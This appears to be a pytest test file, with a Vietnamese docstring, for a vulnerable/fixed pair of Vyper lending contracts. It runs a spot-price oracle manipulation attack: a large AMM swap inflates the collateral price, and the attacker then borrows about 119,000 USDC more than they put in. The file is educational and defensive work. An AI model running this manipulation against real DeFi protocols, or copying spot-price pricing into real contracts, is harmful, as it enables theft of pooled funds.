"""
Cặp oracle/SpotLending (.vy): thao túng giá spot.
Bối cảnh: pool MiniAMM 100 WETH / 200.000 USDC (giá 2.000); lending có 500.000 USDC; attacker có 200.000 USDC.
Kịch bản:
  1. attacker swap 200.000 USDC → ≈ 49,92 WETH, giá spot bị đẩy lên ≈ 7.988
  2. depositCollateral(toàn bộ WETH vừa mua)
  3. borrow(maxBorrow(attacker))     → ≈ 319.040 USDC
  4. Lãi = USDC cuối − 200.000 ≈ 119.040 USDC (bỏ mặc tài sản thế chấp, không trả nợ)
  Fixed: maxBorrow tính theo giá 2.000 → chỉ vay ≈ 79.880 → lỗ ≈ 120.000.
"""
import boa
import pytest

from tests.conftest import E18, MAX_UINT, load_dev

GROUP, EXT = "oracle", ".vy"
CAPITAL = 200_000 * E18


def setup_lending(name, weth, usdc, amm):
    lending = load_dev(GROUP, name + EXT, weth.address, usdc.address, amm.address)
    usdc.mint(lending.address, 500_000 * E18)
    return lending


@pytest.fixture(params=["Vuln_SpotLending", "Fixed_SpotLending"])
def lending(request, weth, usdc, amm):
    return setup_lending(request.param, weth, usdc, amm)


def test_normal_usage(lending, weth, usdc, alice):
    """alice thế chấp 1 WETH (giá 2.000) → vay tối đa 1.600; vay 1.600,01 revert; trả nợ được."""
    weth.mint(alice, E18)
    with boa.env.prank(alice):
        weth.approve(lending.address, MAX_UINT)
        usdc.approve(lending.address, MAX_UINT)
        lending.depositCollateral(E18)
        assert lending.maxBorrow(alice) == 1_600 * E18
        with boa.reverts("undercollateralized"):
            lending.borrow(1_600 * E18 + 1)
        lending.borrow(1_000 * E18)
        lending.repay(1_000 * E18)
    assert lending.debt(alice) == 0 and usdc.balanceOf(alice) == 0


def attack(lending, weth, usdc, amm, attacker):
    usdc.mint(attacker, CAPITAL)
    with boa.env.prank(attacker):
        usdc.approve(amm.address, MAX_UINT)
        bought = amm.swap(usdc.address, CAPITAL, 0)
        weth.approve(lending.address, MAX_UINT)
        lending.depositCollateral(bought)
        lending.borrow(lending.maxBorrow(attacker))
    return usdc.balanceOf(attacker) - CAPITAL


def test_exploit_vuln(weth, usdc, amm, attacker):
    lending = setup_lending("Vuln_SpotLending", weth, usdc, amm)
    profit = attack(lending, weth, usdc, amm, attacker)
    assert profit > 100_000 * E18


def test_exploit_fixed(weth, usdc, amm, attacker):
    lending = setup_lending("Fixed_SpotLending", weth, usdc, amm)
    profit = attack(lending, weth, usdc, amm, attacker)
    assert profit < 0
